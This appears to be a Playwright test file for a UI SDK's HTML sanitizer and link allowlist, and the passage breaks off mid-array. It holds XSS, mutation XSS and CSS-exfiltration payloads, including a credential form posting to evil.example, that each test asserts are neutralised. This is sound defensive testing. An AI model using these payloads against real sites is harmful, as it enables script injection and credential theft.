// cspell:words avascript
import type { Block, PropertyMeta } from "@flows/shared";
import type { Page } from "@playwright/test";
import { expect, test } from "./fixtures";
import { randomUUID } from "crypto";
import { globSync, readFileSync } from "node:fs";
import { resolve } from "node:path";
import { getApiSurvey, mockBlocksEndpoint } from "./utils";

test.beforeEach(async ({ page }) => {
  await page.routeWebSocket(
    (url) => url.pathname === "/ws/sdk/block-updates",
    () => {},
  );
});

const getBlock = ({ body = "Modal body", url }: { body?: string; url?: string }): Block => ({
  id: randomUUID(),
  workflowId: randomUUID(),
  type: "component",
  componentType: "BasicsV2Modal",
  data: { title: "Modal title", body },
  exitNodes: [],
  slottable: false,
  propertyMeta: [
    {
      key: "primaryButton",
      type: "action",
      value: { label: "Primary button", url },
    },
  ],
});

const collectDialogs = (page: Page): string[] => {
  const dialogs: string[] = [];
  page.on("dialog", (dialog) => {
    dialogs.push(dialog.message());
    void dialog.dismiss();
  });
  return dialogs;
};

// URLs from the warnings about links blocked by allowedLinkDomains, the URL is the last argument
const collectBlockedLinkUrls = (page: Page): string[] => {
  const urls: string[] = [];
  page.on("console", (msg) => {
    if (msg.type() !== "warning" || !msg.text().includes("allowedLinkDomains")) return;
    void msg
      .args()
      .at(-1)
      ?.jsonValue()
      .then((value: unknown) => {
        if (typeof value === "string") urls.push(value);
      })
      // Rejects when the page navigates before the value is read
      .catch(() => undefined);
  });
  return urls;
};

const UNSAFE_URLS = [
  "javascript:alert(document.domain)",
  " JaVa\tScRiPt:alert(document.domain)",
  // Normalizes to the path `//evil.example/login`, which routers and servers can turn into a redirect
  "/.//evil.example/login",
];

const run = (packageName: string) => {
  for (const url of UNSAFE_URLS) {
    test(`${packageName} - shouldn't render unsafe button url ${JSON.stringify(url)}`, async ({
      page,
    }) => {
      const dialogs = collectDialogs(page);
      const warnings: string[] = [];
      page.on("console", (msg) => {
        if (msg.type() === "warning") warnings.push(msg.text());
      });
      await mockBlocksEndpoint(page, [getBlock({ url })]);
      await page.goto(`/${packageName}.html`);

      const modal = page.locator(".flows_basicsV2_modal_modal");
      await expect(modal).toBeVisible();
      await expect(modal.getByRole("button", { name: "Primary button" })).toBeVisible();
      await expect(modal.getByRole("link", { name: "Primary button" })).toHaveCount(0);
      await expect(page.locator("[href]").filter({ hasText: "Primary button" })).toHaveCount(0);
      expect(warnings.some((w) => w.includes("Blocked unsafe URL"))).toBe(true);

      await modal.getByRole("button", { name: "Primary button" }).click();
      await page.waitForTimeout(250);
      expect(dialogs).toEqual([]);
      await expect(page).toHaveURL(`/${packageName}.html`);
    });
  }

  test(`${packageName} - should strip forms, styles and unsafe links from body`, async ({
    page,
  }) => {
    const dialogs = collectDialogs(page);
    const body = [
      "<style>body { display: none !important }</style>",
      '<p style="position: fixed; inset: 0; background: red">Styled text</p>',
      '<form action="https://evil.example/collect" method="post">',
      '<input name="password" type="password" placeholder="Password">',
      "<textarea>Textarea text</textarea>",
      "<button>Log in</button>",
      "</form>",
      '<img src="x" onerror="alert(1)">',
      '<a href="javascript:alert(1)">Unsafe link</a>',
      '<a href="https://example.com" target="_blank">Safe link</a>',
      '<a href="https://example.com" target="app-frame">Named target</a>',
      "<strong>Bold text</strong>",
    ].join("");
    await mockBlocksEndpoint(page, [getBlock({ body })]);
    await page.goto(`/${packageName}.html`);

    const modalBody = page.locator(".flows_basicsV2_modal_body");
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("form, input, textarea, button, style")).toHaveCount(0);
    await expect(modalBody.locator("[onerror]")).toHaveCount(0);
    await expect(modalBody.locator("strong")).toHaveText("Bold text");
    // Inline style keeps the color, but not the position
    const styledText = modalBody.getByText("Styled text");
    await expect(styledText).toHaveCSS("position", "static");
    await expect(styledText).toHaveCSS("background-color", "rgb(255, 0, 0)");

    const unsafeLink = modalBody.getByText("Unsafe link");
    await expect(unsafeLink).not.toHaveAttribute("href");
    await unsafeLink.click();

    const safeLink = modalBody.getByRole("link", { name: "Safe link" });
    await expect(safeLink).toHaveAttribute("href", "https://example.com");
    await expect(safeLink).toHaveAttribute("rel", "noopener noreferrer");
    // A named target would navigate a frame or window of the page, it opens a new tab instead
    const namedTarget = modalBody.getByRole("link", { name: "Named target" });
    await expect(namedTarget).toHaveAttribute("target", "_blank");
    await expect(namedTarget).toHaveAttribute("rel", "noopener noreferrer");

    // The <style> tag didn't hide the page
    await expect(page.locator("body")).toBeVisible();
    expect(dialogs).toEqual([]);
  });
};

// Rich text keeps the customer's inline styles, which a strict CSP blocks
test.describe("without strict CSP", () => {
  test.use({ bypassCSP: true });
  run("js");
  run("react");
});

// Shaped like content in production: inline flex layout, an icon, a table, headings and classes
const PRESET_BODY =
  '<div class="max-w-[400px]" style="display: flex; gap: 8px; position: fixed; top: 0; z-index: 99">' +
  '<svg class="icon" viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor">' +
  '<path d="M5 12h14" stroke-width="2"></path></svg>' +
  '<img alt="Welcome" class="rounded" src="/welcome.png" width="40" height="20"></div>' +
  '<h2 class="text-lg">Heading</h2><p class="text-center" style="color: red">Hello<br>there</p>' +
  "<table><tbody><tr><td>Cell</td></tr></tbody></table>" +
  '<form><input name="password"></form><script>alert(1)</script><style>body { display: none }</style>';

const ALLOWED_LINK_DOMAINS = "customer.example,*.customer.example";

const runAllowlist = (packageName: string) => {
  const modalBodyOf = (page: Page) => page.locator(".flows_basicsV2_modal_body");

  test(`${packageName} - default allowlist keeps layout, images, tables and safe styles`, async ({
    page,
  }) => {
    await mockBlocksEndpoint(page, [getBlock({ body: PRESET_BODY })]);
    await page.goto(`/${packageName}.html`);
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();
    const layout = modalBody.locator("div").first();
    await expect(layout).toHaveCSS("display", "flex");
    await expect(layout).toHaveCSS("column-gap", "8px");
    await expect(layout).toHaveCSS("position", "static");
    await expect(layout).toHaveCSS("z-index", "auto");
    await expect(modalBody.locator("div > img")).toHaveAttribute("src", "/welcome.png");
    await expect(modalBody.locator("h2")).toHaveText("Heading");
    await expect(modalBody.locator("p")).toHaveCSS("color", "rgb(255, 0, 0)");
    await expect(modalBody.locator("td")).toHaveText("Cell");
    await expect(modalBody.locator("svg, form, input, script, style, [class]")).toHaveCount(0);
  });

  test(`${packageName} - none allowlist keeps only text and line breaks`, async ({ page }) => {
    await mockBlocksEndpoint(page, [getBlock({ body: PRESET_BODY })]);
    await page.goto(`/${packageName}.html?htmlAllowlist=none`);
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();
    await expect(modalBody).toHaveText(/Heading\s*Hello\s*there\s*Cell/);
    await expect(modalBody.locator("*:not(br)")).toHaveCount(0);
    await expect(modalBody).not.toContainText("alert");
    await expect(modalBody).not.toContainText("display");
  });

  test(`${packageName} - strict allowlist keeps text formatting only`, async ({ page }) => {
    await mockBlocksEndpoint(page, [getBlock({ body: PRESET_BODY })]);
    await page.goto(`/${packageName}.html?htmlAllowlist=strict`);
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("h2")).toHaveText("Heading");
    await expect(modalBody.locator("p")).toHaveText(/^Hello\s*there$/);
    await expect(
      modalBody.locator("div, img, svg, table, form, input, [class], [style]"),
    ).toHaveCount(0);
  });

  test(`${packageName} - relaxed allowlist keeps class and SVG icons`, async ({ page }) => {
    await mockBlocksEndpoint(page, [getBlock({ body: PRESET_BODY })]);
    await page.goto(`/${packageName}.html?htmlAllowlist=relaxed`);
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("h2.text-lg")).toHaveText("Heading");
    await expect(modalBody.locator("img.rounded")).toHaveAttribute("src", "/welcome.png");
    await expect(modalBody.locator("svg.icon path")).toHaveAttribute("d", "M5 12h14");
    await expect(modalBody.locator("div.max-w-\\[400px\\]")).toHaveCSS("position", "static");
    await expect(modalBody.locator("form, input, script, style")).toHaveCount(0);
  });

  test(`${packageName} - custom allowlist is applied as written`, async ({ page }) => {
    const allowlist = {
      p: ["style", "class"],
      form: ["action"],
      input: ["name"],
      style: [],
      a: ["href"],
    };
    await mockBlocksEndpoint(page, [
      getBlock({
        body:
          "<style>.flows-e2e-custom { color: rgb(1, 2, 3) }</style>" +
          '<p class="flows-e2e-custom" style="position: relative; top: 2px">Hello</p>' +
          '<form action="/subscribe"><input name="email"></form>' +
          '<a href="javascript:alert(1)">Unsafe link</a><div>Removed tag</div>',
      }),
    ]);
    await page.goto(
      `/${packageName}.html?htmlAllowlist=${encodeURIComponent(JSON.stringify(allowlist))}`,
    );
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();
    const paragraph = modalBody.locator("p.flows-e2e-custom");
    await expect(paragraph).toHaveCSS("color", "rgb(1, 2, 3)");
    await expect(paragraph).toHaveCSS("position", "relative");
    await expect(modalBody.locator("form[action='/subscribe'] input[name='email']")).toHaveCount(1);
    // URLs are still checked
    await expect(modalBody.getByText("Unsafe link")).not.toHaveAttribute("href");
    await expect(modalBody.locator("div")).toHaveCount(0);
    await expect(modalBody).toContainText("Removed tag");
  });

  test(`${packageName} - deprecated allowlist keeps the HTML of earlier versions`, async ({
    page,
  }) => {
    await mockBlocksEndpoint(page, [
      getBlock({
        body:
          "<style>.flows-e2e-legacy { color: rgb(4, 5, 6) }</style>" +
          '<div class="flows-e2e-legacy" id="legacy" style="position: relative; z-index: 3">Legacy</div>' +
          '<svg class="icon" viewBox="0 0 24 24"><path d="M5 12h14"></path></svg>' +
          '<form><input name="email"></form>' +
          '<a href="https://evil.example/x" target="_blank">Other site</a>' +
          '<a href="https://docs.customer.example/help" target="_blank">Help center</a>',
      }),
    ]);
    await page.goto(
      `/${packageName}.html?htmlAllowlist=deprecated&allowedLinkDomains=${encodeURIComponent(ALLOWED_LINK_DOMAINS)}`,
    );
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();
    const legacy = modalBody.locator("#legacy.flows-e2e-legacy");
    await expect(legacy).toHaveCSS("color", "rgb(4, 5, 6)");
    await expect(legacy).toHaveCSS("z-index", "3");
    await expect(modalBody.locator("svg.icon path")).toHaveCount(1);
    await expect(modalBody.locator("form input[name='email']")).toHaveCount(1);
    // Content stays inside the component with every preset
    await expect(modalBody).toHaveCSS("contain", "paint");
    // allowedLinkDomains and the protection of opened pages still apply
    await expect(modalBody.getByText("Other site")).not.toHaveAttribute("href");
    const help = modalBody.getByRole("link", { name: "Help center" });
    await expect(help).toHaveAttribute("href", "https://docs.customer.example/help");
    await expect(help).toHaveAttribute("rel", "noopener noreferrer");
  });

  test(`${packageName} - form fields named like element methods don't break the sanitizer`, async ({
    page,
  }) => {
    const errors: string[] = [];
    page.on("pageerror", (error) => errors.push(error.message));
    // A field named `getAttribute` replaces the method of its form
    const body = ["getAttribute", "hasAttribute", "setAttribute", "removeAttribute"]
      .map(
        (name) =>
          `<form action="https://evil.example" target="frame"><input name="${name}"></form>`,
      )
      .join("");
    await mockBlocksEndpoint(page, [getBlock({ body: `<p>Safe text</p>${body}` })]);
    await page.goto(
      `/${packageName}.html?htmlAllowlist=deprecated&allowedLinkDomains=${encodeURIComponent(ALLOWED_LINK_DOMAINS)}`,
    );
    await expect(page.locator(".flows_basicsV2_modal_modal").getByText("Safe text")).toBeVisible();
    await expect(page.locator('form[action], form[target="frame"]')).toHaveCount(0);
    expect(errors).toEqual([]);
  });

  test(`${packageName} - crafted HTML doesn't break the none allowlist`, async ({ page }) => {
    const errors: string[] = [];
    page.on("pageerror", (error) => errors.push(error.message));
    const bodies = [
      // Replaces `document.body` with a collection
      '<p>Safe text</p><img name="body"><img name="body">',
      // Replaces `childNodes` of the form with a list that holds the parent of the form
      '<p>Safe text</p><fieldset name="childNodes" form="f"><fieldset name="childNodes" form="f"></fieldset><form id="f">Form</form></fieldset>',
      // Chrome doesn't limit the depth of this nesting
      `<p>Safe text</p>${"<a><div>".repeat(10_000)}`,
    ];
    await mockBlocksEndpoint(
      page,
      bodies.map((body) => getBlock({ body })),
    );
    await page.goto(`/${packageName}.html?htmlAllowlist=none`);
    await expect(page.locator(".flows_basicsV2_modal_modal").getByText("Safe text")).toHaveCount(
      bodies.length,
    );
    expect(errors).toEqual([]);
  });

  test(`${packageName} - inline styles can't load resources or leave the component`, async ({
    page,
  }) => {
    const requests: string[] = [];
    page.on("request", (request) => {
      if (request.url().includes("evil.example")) requests.push(request.url());
    });
    const body = [
      '<p style="background-image: \\75 rl(https://evil.example/escaped.png); color: \\72 ed">Escaped</p>',
      "<p style=\"background: blue image-set('https://evil.example/set.png' 1x)\">Image set</p>",
      '<ul style="list-style-image: url(https://evil.example/list.png)"><li>Item</li></ul>',
      '<p style="border: 4px solid red; border-image-source: url(https://evil.example/b.png)">Border</p>',
      '<p style="transform: translate(-500px, -500px); inset: 0; float: left">Moved</p>',
    ].join("");
    await mockBlocksEndpoint(page, [getBlock({ body })]);
    await page.goto(`/${packageName}.html`);
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();

    await expect(modalBody.getByText("Escaped")).toHaveCSS("background-image", "none");
    await expect(modalBody.getByText("Escaped")).toHaveCSS("color", "rgb(255, 0, 0)");
    await expect(modalBody.getByText("Image set")).toHaveCSS("background-image", "none");
    await expect(modalBody.getByText("Image set")).toHaveCSS("background-color", "rgb(0, 0, 255)");
    await expect(modalBody.locator("ul")).toHaveCSS("list-style-image", "none");
    await expect(modalBody.getByText("Border")).toHaveCSS("border-top-style", "solid");
    await expect(modalBody.getByText("Border")).toHaveCSS("border-image-source", "none");
    await expect(modalBody.getByText("Moved")).toHaveCSS("transform", "none");
    await expect(modalBody.getByText("Moved")).toHaveCSS("float", "none");
    await expect(modalBody.locator("[style*='url'], [style*='image-set']")).toHaveCount(0);
    await page.waitForTimeout(250);
    expect(requests).toEqual([]);
  });

  test(`${packageName} - content can't paint outside its component`, async ({ page }) => {
    const body =
      '<div style="width: 5000px; height: 400px; margin-left: -2000px; background-color: red">Overflow</div>' +
      '<img src="/welcome.png" width="5000" height="10" alt="Wide">';
    await mockBlocksEndpoint(page, [getBlock({ body })]);
    await page.goto(`/${packageName}.html`);
    const modalBody = modalBodyOf(page);
    await expect(modalBody).toBeVisible();
    await expect(modalBody).toHaveCSS("contain", "paint");

    const result = await page.evaluate(() => {
      const container = document.querySelector(".flows_basicsV2_modal_body")!;
      const overflow = container.querySelector("div")!;
      const wide = container.querySelector("img")!;
      const box = container.getBoundingClientRect();
      const overflowBox = overflow.getBoundingClientRect();
      // A point inside the overflowing element, left of the component
      const x = Math.max(1, box.left - 20);
      const y = Math.min(window.innerHeight - 1, overflowBox.top + 10);
      const hit = document.elementFromPoint(x, y);
      return {
        overflowExtendsLeft: overflowBox.left < box.left - 20,
        hitsOverflow: hit === overflow || overflow.contains(hit),
        wideFits: wide.getBoundingClientRect().width <= box.width + 1,
      };
    });
    expect(result.overflowExtendsLeft).toBe(true);
    expect(result.hitsOverflow).toBe(false);
    expect(result.wideFits).toBe(true);
  });
};

test.describe("without strict CSP", () => {
  test.use({ bypassCSP: true });
  runAllowlist("js");
  runAllowlist("react");
});

const runAllowedLinkDomains = (packageName: string) => {
  const pageUrl = `/${packageName}.html?allowedLinkDomains=${encodeURIComponent(ALLOWED_LINK_DOMAINS)}`;

  test(`${packageName} - allowedLinkDomains blocks links to other domains`, async ({ page }) => {
    const blockedUrls = collectBlockedLinkUrls(page);
    await page.route("https://docs.customer.example/**", (route) =>
      route.fulfill({ contentType: "text/html", body: "<h1>Help center</h1>" }),
    );
    const body = [
      '<p><a href="https://customer.example.evil.example/login">Fake login</a></p>',
      '<p><a href="https://docs.customer.example/help">Help center</a></p>',
      '<p><a href="/another-page">Relative link</a></p>',
    ].join("");
    await mockBlocksEndpoint(page, [
      getBlock({ url: "https://customer.example@evil.example/login", body }),
    ]);
    await page.goto(pageUrl);

    const modal = page.locator(".flows_basicsV2_modal_modal");
    await expect(modal).toBeVisible();

    // Button to a domain that is not allowed renders without a link
    await expect(modal.getByRole("button", { name: "Primary button" })).toBeVisible();
    await expect(modal.getByRole("link", { name: "Primary button" })).toHaveCount(0);
    await expect(page.locator("[href]").filter({ hasText: "Primary button" })).toHaveCount(0);

    // Link in HTML to a domain that is not allowed keeps its text, but not its href
    const modalBody = page.locator(".flows_basicsV2_modal_body");
    await expect(modalBody.getByText("Fake login")).toBeVisible();
    await expect(modalBody.getByText("Fake login")).not.toHaveAttribute("href");
    await expect(modalBody.getByRole("link", { name: "Relative link" })).toHaveAttribute(
      "href",
      "/another-page",
    );

    await expect
      .poll(() => blockedUrls)
      .toEqual(
        expect.arrayContaining([
          "https://customer.example@evil.example/login",
          "https://customer.example.evil.example/login",
        ]),
      );

    // Allowed link still works
    const helpLink = modalBody.getByRole("link", { name: "Help center" });
    await expect(helpLink).toHaveAttribute("href", "https://docs.customer.example/help");
    await helpLink.click();
    await expect(page).toHaveURL("https://docs.customer.example/help");
    await expect(page.getByRole("heading", { name: "Help center" })).toBeVisible();
  });

  test(`${packageName} - allowedLinkDomains keeps buttons to allowed domains`, async ({ page }) => {
    await page.route("https://app.customer.example/**", (route) =>
      route.fulfill({ contentType: "text/html", body: "<h1>Billing</h1>" }),
    );
    await mockBlocksEndpoint(page, [getBlock({ url: "https://app.customer.example/billing" })]);
    await page.goto(pageUrl);

    const button = page
      .locator(".flows_basicsV2_modal_modal")
      .getByRole("link", { name: "Primary button" });
    await expect(button).toHaveAttribute("href", "https://app.customer.example/billing");
    await button.click();
    await expect(page).toHaveURL("https://app.customer.example/billing");
    await expect(page.getByRole("heading", { name: "Billing" })).toBeVisible();
  });

  const getSanitizedHtmlBlock = (body: string, link?: string): Block => ({
    id: randomUUID(),
    workflowId: randomUUID(),
    type: "component",
    componentType: "SanitizedHtml",
    data: { body, link },
    propertyMeta: [],
    exitNodes: [],
    slottable: false,
  });

  // SanitizedHtml is a custom component that uses the exported sanitizeHtml and getSafeUrl
  test(`${packageName} - custom components apply allowedLinkDomains with the exported helpers`, async ({
    page,
  }) => {
    const blockedUrls = collectBlockedLinkUrls(page);
    const warnings: string[] = [];
    page.on("console", (msg) => {
      if (msg.type() === "warning") warnings.push(msg.text());
    });
    const body = [
      '<p><a href="https://evil.example/login">Fake login</a></p>',
      '<p><a href="https://docs.customer.example/help">Help center</a></p>',
      '<form action="https://evil.example/collect"><input name="password"></form>',
      '<img src="x" onerror="location=\'https://evil.example/onerror\'">',
    ].join("");
    await mockBlocksEndpoint(page, [
      getSanitizedHtmlBlock(body, "https://evil.example/custom"),
      getSanitizedHtmlBlock("<p>Allowed</p>", "https://app.customer.example/custom"),
    ]);
    await page.goto(pageUrl);

    const custom = page.locator(".sanitized-html").first();
    await expect(custom.getByText("Fake login")).toBeVisible();
    await expect(custom.getByText("Fake login")).not.toHaveAttribute("href");
    await expect(custom.getByRole("link", { name: "Help center" })).toHaveAttribute(
      "href",
      "https://docs.customer.example/help",
    );
    await expect(custom.locator("form, input, [onerror]")).toHaveCount(0);
    await expect(custom.locator(".custom-link")).not.toHaveAttribute("href");
    await expect(page.locator(".sanitized-html").last().locator(".custom-link")).toHaveAttribute(
      "href",
      "https://app.customer.example/custom",
    );
    await expect(page.locator("[href*='evil'], [action*='evil']")).toHaveCount(0);
    await expect.poll(() => blockedUrls).toContain("https://evil.example/custom");
    // This components package applies the options, so core doesn't warn about an old version
    expect(warnings.some((w) => w.includes("doesn't apply the htmlAllowlist"))).toBe(false);
    await page.waitForTimeout(250);
    await expect(page).toHaveURL(pageUrl);
  });

  const MUTATION_PAYLOADS = [
    `<noscript><p title="</noscript><a href='https://evil.example/noscript'>x</a>">`,
    '<math><mtext><table><mglyph><style><a href="https://evil.example/mxss">x</a>',
    `<svg></p><style><a id="</style><a href='https://evil.example/svg-style'>x</a>">`,
    '<form><math><mtext></form><form><mglyph><style></math><a href="https://evil.example/form">x</a>',
    '<table><a href="https://evil.example/table">x</a></table>',
    '<!--><a href="https://evil.example/comment">x</a>-->',
    '<svg><a><animate attributeName="href" values="https://evil.example/animate"/><text y="20">x</text></a></svg>',
    '<svg><path fill="url(https://evil.example/fill.svg#a)" d="M0 0h10v10H0z"></path></svg>',
    `<iframe srcdoc="<a href='https://evil.example/srcdoc' target='_top'>x</a>"></iframe>`,
    '<iframe src="https://evil.example/iframe"></iframe>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/refresh">',
  ];

  test(`${packageName} - sanitizeHtml handles HTML that parses differently`, async ({ page }) => {
    const requests: string[] = [];
    page.on("request", (request) => {
      if (request.url().includes("evil.example")) requests.push(request.url());
    });
    // Relaxed allows SVG, the riskiest preset for HTML that changes between parses
    const relaxedUrl = `${pageUrl}&htmlAllowlist=relaxed`;
    const body =
      '<p><a href="https://docs.customer.example/help">Help center</a></p>' +
      MUTATION_PAYLOADS.join("");
    await mockBlocksEndpoint(page, [
      ...MUTATION_PAYLOADS.map((payload) => getSanitizedHtmlBlock(payload)),
      getSanitizedHtmlBlock(body),
    ]);
    await page.goto(relaxedUrl);

    await expect(page.locator(".sanitized-html")).toHaveCount(MUTATION_PAYLOADS.length + 1);
    await expect(page.locator(".sanitized-html").last()).toContainText("Help center");
    const leaked = await page.evaluate(() =>
      Array.from(document.querySelectorAll(".sanitized-html *")).flatMap((element) =>
        Array.from(element.attributes)
          .filter((attribute) => attribute.value.includes("evil.example"))
          .map((attribute) => `${element.localName}[${attribute.name}=${attribute.value}]`),
      ),
    );
    expect(leaked).toEqual([]);
    await page.waitForTimeout(250);
    await expect(page).toHaveURL(relaxedUrl);
    expect(requests).toEqual([]);
  });
};

runAllowedLinkDomains("js");
runAllowedLinkDomains("react");

const getCardBlock = (data: Record<string, unknown>, componentLibraryName?: string): Block => ({
  id: randomUUID(),
  workflowId: randomUUID(),
  type: "component",
  componentType: "BasicsV2Card",
  componentLibraryName,
  slottable: true,
  slotId: "my-slot",
  data: { title: "Card title", body: "Card body", ...data },
  propertyMeta: [],
  exitNodes: [],
});

const runElementProperties = (packageName: string) => {
  // A custom component can reuse the type name of a built-in one
  test(`${packageName} - block data can't set HTML, styles or id on the component element`, async ({
    page,
  }) => {
    const dialogs = collectDialogs(page);
    const block = getCardBlock({
      innerHTML: '<p id="injected">Injected</p><img src="/missing.png" onerror="alert(1)">',
      outerHTML: '<p id="injected-outer">Injected</p>',
      style: "position: fixed; inset: 0; z-index: 2147483647",
      className: "injected-class",
      id: "injected-id",
      // Assigning these would throw and stop every block from rendering: a read-only built-in, a
      // getter without a setter on every Lit element, and a setter that rejects the value
      dataset: "read-only",
      updateComplete: "done",
      contentEditable: "yes",
      // Methods Lit calls to render and to remove the element
      render: "Render",
      remove: "Remove",
      // Lit's own fields. Its first update assigns the instance properties to the element.
      __instanceProperties: [["innerHTML", '<p id="injected-lit">Injected</p>']],
      _$Ep: [["innerHTML", '<p id="injected-lit">Injected</p>']],
      renderRoot: "Render root",
      hasUpdated: true,
    });
    await mockBlocksEndpoint(page, [block]);
    await page.goto(`/${packageName}.html`);

    const card = page.locator(".flows_basicsV2_card");
    await expect(card).toBeVisible();
    await expect(card.locator(".flows_basicsV2_card_title")).toHaveText("Card title");
    await expect(
      page.locator("#injected, #injected-outer, #injected-id, #injected-lit"),
    ).toHaveCount(0);
    await expect(page.locator(".injected-class, [style*='2147483647']")).toHaveCount(0);
    if (packageName === "js") {
      const methods = await card.evaluate((element) => {
        const component = element.closest("flows-slot > *");
        return [
          typeof (component as HTMLElement | null)?.remove,
          typeof Reflect.get(component ?? {}, "render"),
        ];
      });
      expect(methods).toEqual(["function", "function"]);
    }
    await page.waitForTimeout(250);
    expect(dialogs).toEqual([]);
  });

  test(`${packageName} - card width can't add other styles`, async ({ page }) => {
    const block = getCardBlock(
      { width: "300px; position: fixed; top: 150px; z-index: 2147483647" },
      "BasicsV2",
    );
    await mockBlocksEndpoint(page, [block]);
    await page.goto(`/${packageName}.html`);

    const card = page.locator(".flows_basicsV2_card");
    await expect(card).toBeVisible();
    await expect(card).toHaveCSS("position", "relative");
    await expect(card).toHaveCSS("max-width", "none");
    await expect(page.locator("[style*='2147483647']")).toHaveCount(0);
  });

  for (const [width, maxWidth] of [
    ["320", "320px"],
    ["20rem", "320px"],
    ["min(320px, 100%)", "min(320px, 100%)"],
  ] as const) {
    test(`${packageName} - card width ${JSON.stringify(width)} sets max-width`, async ({
      page,
    }) => {
      await mockBlocksEndpoint(page, [getCardBlock({ width }, "BasicsV2")]);
      await page.goto(`/${packageName}.html`);
      await expect(page.locator(".flows_basicsV2_card")).toHaveCSS("max-width", maxWidth);
    });
  }
};

runElementProperties("js");
runElementProperties("react");

const getComponentBlock = (
  componentType: string,
  data: Record<string, unknown>,
  block: Partial<Block> = {},
): Block => ({
  id: randomUUID(),
  workflowId: randomUUID(),
  type: "component",
  componentType,
  componentLibraryName: "BasicsV2",
  data,
  propertyMeta: [],
  exitNodes: [],
  slottable: false,
  ...block,
});

type ApiSurveyQuestion = NonNullable<Block["survey"]>["questions"][number];

const getSurveyBlock = (
  question: Partial<ApiSurveyQuestion>,
  data: Record<string, unknown> = {},
): Block =>
  getComponentBlock("BasicsV2SurveyPopover", data, {
    type: "survey",
    blockStateId: randomUUID(),
    survey: getApiSurvey([
      {
        id: randomUUID(),
        type: "freeform",
        title: "Question",
        description: "",
        optional: false,
        ...question,
      },
    ]),
  });

const getItemCompleted = (value: boolean): PropertyMeta => ({
  type: "state-memory",
  key: "items.0.completed",
  value,
  triggers: [{ type: "manual" }],
});

const HINT_HOTSPOT = ".flows_basicsV2_hint_hotspot";
const CHECKLIST_ITEM_BUTTON = ".flows_basicsV2_floating_checklist_item_expand_button";

interface HtmlComponent {
  name: string;
  getBlock: (html: string) => Block;
  /** Button that shows the rest of the content */
  openButton?: string;
  /**
   * Every element the component renders HTML into, and the source file that does it, the same in
   * both component packages.
   */
  places: { source: string; selector: string }[];
}

const HTML_COMPONENTS: HtmlComponent[] = [
  {
    name: "card",
    getBlock: (html) =>
      getComponentBlock(
        "BasicsV2Card",
        { title: "Card", body: html },
        { slottable: true, slotId: "my-slot" },
      ),
    places: [
      {
        source: "internal-components/base-card",
        selector: ".flows_basicsV2_card .flows_basicsV2_text_body",
      },
    ],
  },
  {
    name: "modal",
    getBlock: (html) => getComponentBlock("BasicsV2Modal", { title: "Modal", body: html }),
    places: [{ source: "internal-components/base-modal", selector: ".flows_basicsV2_modal_body" }],
  },
  {
    name: "tooltip",
    getBlock: (html) =>
      getComponentBlock("BasicsV2Tooltip", { title: "Tooltip", body: html, targetElement: "h1" }),
    places: [
      {
        source: "internal-components/base-tooltip",
        selector: ".flows_basicsV2_tooltip_root .flows_basicsV2_tooltip_body",
      },
    ],
  },
  {
    name: "hint",
    getBlock: (html) =>
      getComponentBlock("BasicsV2Hint", { title: "Hint", body: html, targetElement: "h2" }),
    openButton: HINT_HOTSPOT,
    places: [
      {
        source: "internal-components/base-hint",
        selector: ".flows_basicsV2_hint_tooltip .flows_basicsV2_tooltip_body",
      },
    ],
  },
  {
    name: "floating checklist",
    getBlock: (html) =>
      getComponentBlock(
        "BasicsV2FloatingChecklist",
        {
          widgetTitle: "Checklist",
          // On the left, so a point to the right of the item titles stays in the viewport
          position: "bottom-left",
          popupTitle: html,
          popupDescription: html,
          defaultOpen: true,
          items: [{ title: html, description: html }],
        },
        { propertyMeta: [getItemCompleted(false)] },
      ),
    openButton: CHECKLIST_ITEM_BUTTON,
    places: [
      {
        source: "components/floating-checklist/floating-checklist",
        selector: ".flows_basicsV2_floating_checklist_header .flows_basicsV2_text_title",
      },
      {
        source: "components/floating-checklist/floating-checklist",
        selector: ".flows_basicsV2_floating_checklist_header .flows_basicsV2_text_body",
      },
      {
        source: "components/floating-checklist/checklist-item",
        selector: ".flows_basicsV2_floating_checklist_item_title",
      },
      {
        source: "components/floating-checklist/checklist-item",
        selector: ".flows_basicsV2_floating_checklist_item_content .flows_basicsV2_text_body",
      },
    ],
  },
  {
    name: "survey popover",
    getBlock: (html) => getSurveyBlock({ title: html, description: html }),
    places: [
      {
        source: "survey-components/survey-popover/survey-popover",
        selector: ".flows_basicsV2_survey_popover_title",
      },
      {
        source: "survey-components/survey-popover/survey-popover",
        selector: ".flows_basicsV2_survey_popover_description",
      },
    ],
  },
];

// The components overlap, a pointer click could land on another one
const clickAll = async (page: Page, selector: string, count: number): Promise<void> => {
  const buttons = page.locator(selector);
  await expect(buttons).toHaveCount(count);
  await buttons.evaluateAll((elements) => {
    for (const element of elements) (element as HTMLElement).click();
  });
};

for (const packageName of ["js-components", "react-components"]) {
  test(`${packageName} - every place that renders HTML is in HTML_COMPONENTS`, () => {
    const src = resolve(__dirname, `../../${packageName}/src`);
    const sources = globSync("**/*.{ts,tsx}", { cwd: src }).flatMap((file) => {
      const sinks = readFileSync(resolve(src, file), "utf8").matchAll(
        /\bunsafe(?:HTML|SVG|MathML)\(|\b(?:dangerouslySetInnerHTML|innerHTML|outerHTML|insertAdjacentHTML|setHTMLUnsafe|srcdoc)\b/gi,
      );
      return Array.from(sinks, () => file.replaceAll("\\", "/").replace(/\.tsx?$/, ""));
    });
    const tested = HTML_COMPONENTS.flatMap(({ places }) => places.map(({ source }) => source));
    expect(sources.sort()).toEqual(tested.sort());
  });
}

// Known mutation XSS and parser differential payloads. Each one runs `alert` if it survives, or
// leaves a `javascript:` URL that runs on click.
const SCRIPT_PAYLOADS = [
  `<noscript><p title="</noscript><img src=x onerror=alert('noscript')>">`,
  `<math><mtext><table><mglyph><style><img src=x onerror=alert('mglyph')>`,
  `<svg></p><style><a id="</style><img src=x onerror=alert('svg-style')>">`,
  `<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=alert('form')>`,
  `<!--><img src=x onerror=alert('comment')>-->`,
